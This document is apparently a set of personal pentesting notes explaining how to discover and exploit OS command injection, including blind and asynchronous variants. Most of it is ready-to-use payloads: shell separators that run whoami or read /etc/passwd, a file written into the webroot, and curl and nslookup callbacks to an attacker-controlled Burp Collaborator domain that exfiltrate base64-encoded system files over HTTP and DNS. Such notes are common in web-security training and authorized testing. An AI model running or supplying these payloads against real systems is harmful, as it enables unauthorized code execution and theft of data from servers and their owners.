# OS Command Injection

## Discovering a Basic Command Injection Vulnerability

OS command injection occurs when a web app passes user input to a system shell command without sanitization. The server executes my input as a shell command.

### Identifying injection points

Features that likely interact with the OS:
- Network utilities (ping, traceroute, nslookup, whois)
- File operations (convert, resize, compress)
- System diagnostics
- Email sending via sendmail
- PDF/screenshot generation (wkhtmltopdf, etc.)

### Basic test payloads

```
; whoami
| whoami
&& whoami
|| whoami
`whoami`
$(whoami)
; sleep 5
```

If any returns unexpected output or causes a delay — injection confirmed.

### Example — ping utility

```
# Normal: ping 8.8.8.8
# Attack: 8.8.8.8; whoami
# Or:     8.8.8.8 | id
# Or:     8.8.8.8 && cat /etc/passwd
```

### Command separator reference

| Separator | Behavior |
|---|---|
| `;` | Run second command regardless of first |
| `&&` | Run second only if first succeeds |
| `\|\|` | Run second only if first fails |
| `\|` | Pipe first output to second |
| `` `cmd` `` | Subshell — substitute output |
| `$(cmd)` | Subshell — modern syntax |
| `%0a` | URL-encoded newline — often acts as separator |

---

## Discovering Blind Command Injection Vulnerabilities

Blind — the command executes but output isn't shown in the response. Detect via side effects.

### Time-based detection

```
; sleep 10
& ping -c 10 127.0.0.1
```

If the response takes 10 extra seconds — injection confirmed.

### Out-of-band detection (DNS callback)

```bash
# Inject a DNS lookup for a domain I control
; nslookup MY_UNIQUE_SUBDOMAIN.burpcollaborator.net
; curl http://MY_UNIQUE_SUBDOMAIN.burpcollaborator.net
```

If a DNS query arrives at my server — confirmed blind RCE.

In Burp: Burp → Collaborator client → copy payload URL → inject it as the callback domain.

---

## Discovering Asynchronous Blind Command Injection Vulnerabilities

Asynchronous blind — the command runs in a background process. The HTTP response returns immediately (no delay), so time-based detection doesn't work directly.

### How to detect asynchronous injection

```bash
# Write to a file — check if it appears later
; echo "pwned" > /var/www/html/pwned.txt
# Then: http://targetsite.com/pwned.txt

# Out-of-band callback with a delay
; (sleep 30 && curl http://MY_SERVER/callback)&
# curl fires 30 seconds later — visible in logs even if HTTP response was instant
```

### Confirming with Burp Collaborator

```bash
; curl http://xxxxxxxx.burpcollaborator.net/async-test
```

Even with an async delay — if the callback arrives, injection is confirmed.

---

## Using Burp Collaborator to Exploit Asynchronous Blind Command Injection

### Setup

```
Burp → Burp Collaborator client → Copy to clipboard
→ Gets: xxxxxxxx.burpcollaborator.net
```

### Inject the callback payload

```bash
; nslookup xxxxxxxx.burpcollaborator.net
; curl http://xxxxxxxx.burpcollaborator.net/`whoami`
; curl "http://xxxxxxxx.burpcollaborator.net/$(cat /etc/passwd | base64 | tr -d '\n')"
```

### Check for interactions

```
Burp Collaborator → Poll now
```

If DNS or HTTP interactions appear — RCE confirmed. The `whoami` output or base64 file contents may appear in the request path.

### Exfiltrating data via DNS

```bash
; host $(cat /etc/passwd | base64 | tr -d '\n' | cut -c1-50).xxxxxxxx.burpcollaborator.net
```

DNS subdomains carry the exfiltrated data. Since DNS labels have a 63-char limit, use `cut` to chunk large outputs and make multiple requests.

---


_@kayShahbaaz (kayn0x)_
